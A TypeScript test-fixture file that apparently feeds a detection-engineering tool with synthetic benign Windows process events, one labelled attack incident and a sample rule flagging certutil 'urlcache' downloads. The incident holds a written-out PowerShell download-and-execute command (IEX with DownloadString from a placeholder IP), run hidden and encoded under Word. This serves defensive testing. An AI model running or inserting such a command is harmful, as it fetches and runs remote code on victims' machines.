// Test fixtures only: a small synthetic benign corpus, a fixture incident and a fixture rule.
// Generated from templates for unit tests; never used outside the test suite, and labelled
// "fixture" in _source so they cannot be mistaken for real telemetry.
import type { ProcEvent } from "../../src/types.ts";
import { psEncode } from "../../src/util/encoding.ts";

const TEMPLATES: { image: string; parent: string; ofn: string; cmd: (i: number) => string }[] = [
  { image: "C:\\Windows\\System32\\svchost.exe", parent: "C:\\Windows\\System32\\services.exe", ofn: "svchost.exe", cmd: (i) => `C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Svc${i % 7}` },
  { image: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", parent: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", ofn: "chrome.exe", cmd: (i) => `"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer --lang=en-US --renderer-client-id=${i}` },
  { image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", parent: "C:\\Windows\\System32\\svchost.exe", ofn: "PowerShell.EXE", cmd: (i) => `powershell.exe -NoProfile -File C:\\Scripts\\backup${i % 3}.ps1` },
  { image: "C:\\Windows\\System32\\cmd.exe", parent: "C:\\Windows\\explorer.exe", ofn: "Cmd.Exe", cmd: (i) => `"C:\\Windows\\system32\\cmd.exe" /c dir C:\\Temp\\folder${i % 5}` },
  { image: "C:\\Windows\\System32\\schtasks.exe", parent: "C:\\Windows\\System32\\cmd.exe", ofn: "schtasks.exe", cmd: () => `schtasks.exe /query /fo csv` },
  { image: "C:\\Windows\\System32\\reg.exe", parent: "C:\\Windows\\System32\\cmd.exe", ofn: "reg.exe", cmd: (i) => `reg.exe query HKLM\\Software\\Vendor${i % 4}` },
  { image: "C:\\Windows\\System32\\msiexec.exe", parent: "C:\\Windows\\explorer.exe", ofn: "msiexec.exe", cmd: (i) => `msiexec.exe /i C:\\Installers\\app${i % 6}.msi /qn` },
  { image: "C:\\Windows\\System32\\conhost.exe", parent: "C:\\Windows\\System32\\cmd.exe", ofn: "CONHOST.EXE", cmd: () => `\\??\\C:\\Windows\\system32\\conhost.exe 0xffffffff -ForceV1` },
  { image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", parent: "C:\\Windows\\explorer.exe", ofn: "PowerShell.EXE", cmd: (i) => `"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -Command Get-Service -Name svc${i % 4}` },
];

export function fixtureBenign(n: number, split: "train" | "holdout", offset = 0): ProcEvent[] {
  const out: ProcEvent[] = [];
  for (let i = 0; i < n; i++) {
    const t = TEMPLATES[(i + offset) % TEMPLATES.length]!;
    out.push({
      id: `fixture-${split}-${String(i).padStart(4, "0")}`,
      UtcTime: "2026-01-01 00:00:00.000",
      Computer: split === "train" ? "FIXTURE-HOST-A" : "FIXTURE-HOST-B",
      User: "FIXTURE\\alice",
      Image: t.image,
      OriginalFileName: t.ofn,
      CommandLine: t.cmd(i + offset),
      ParentImage: t.parent,
      _source: "fixture",
      _label: "benign",
      _split: split,
      _count: 1 + (i % 3),
    });
  }
  return out;
}

export const FIXTURE_SCRIPT = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')";

export function fixtureIncident(): ProcEvent[] {
  return [
    {
      id: "fixture-incident-01",
      UtcTime: "2026-01-01 00:00:01.000",
      Computer: "FIXTURE-HOST-A",
      User: "FIXTURE\\alice",
      Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
      OriginalFileName: "PowerShell.EXE",
      CommandLine: `powershell.exe -nop -w hidden -enc ${psEncode(FIXTURE_SCRIPT)}`,
      ParentImage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
      _source: "fixture",
      _label: "attack",
      _technique: "T1059.001",
    },
  ];
}

/** A fixture "existing ruleset": one rule for an unrelated behaviour, so the incident is unknown. */
export const FIXTURE_RULES = [
  {
    path: "fixture_certutil.yml",
    text: `title: Fixture certutil download
id: 00000000-0000-4000-8000-0000000000aa
level: high
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: 'urlcache'
  condition: selection
`,
  },
];
